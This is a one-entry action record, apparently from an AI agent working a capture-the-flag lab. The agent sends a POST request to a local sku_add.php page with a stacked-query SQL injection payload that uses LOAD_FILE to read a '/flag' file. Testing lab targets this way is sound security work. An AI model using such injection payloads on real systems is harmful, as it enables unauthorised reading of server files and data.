# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, test if sku_add.php is vulnerable to stacked query SQL injection by sending a payload that attempts to read the flag file via SQL","directly_call_identifier":"test_sku_add_sqli_stacked_final","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"sku=test'; SELECT LOAD_FILE('/flag')-- -\u0026name=test\u0026description=test","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_add.php"}}
```

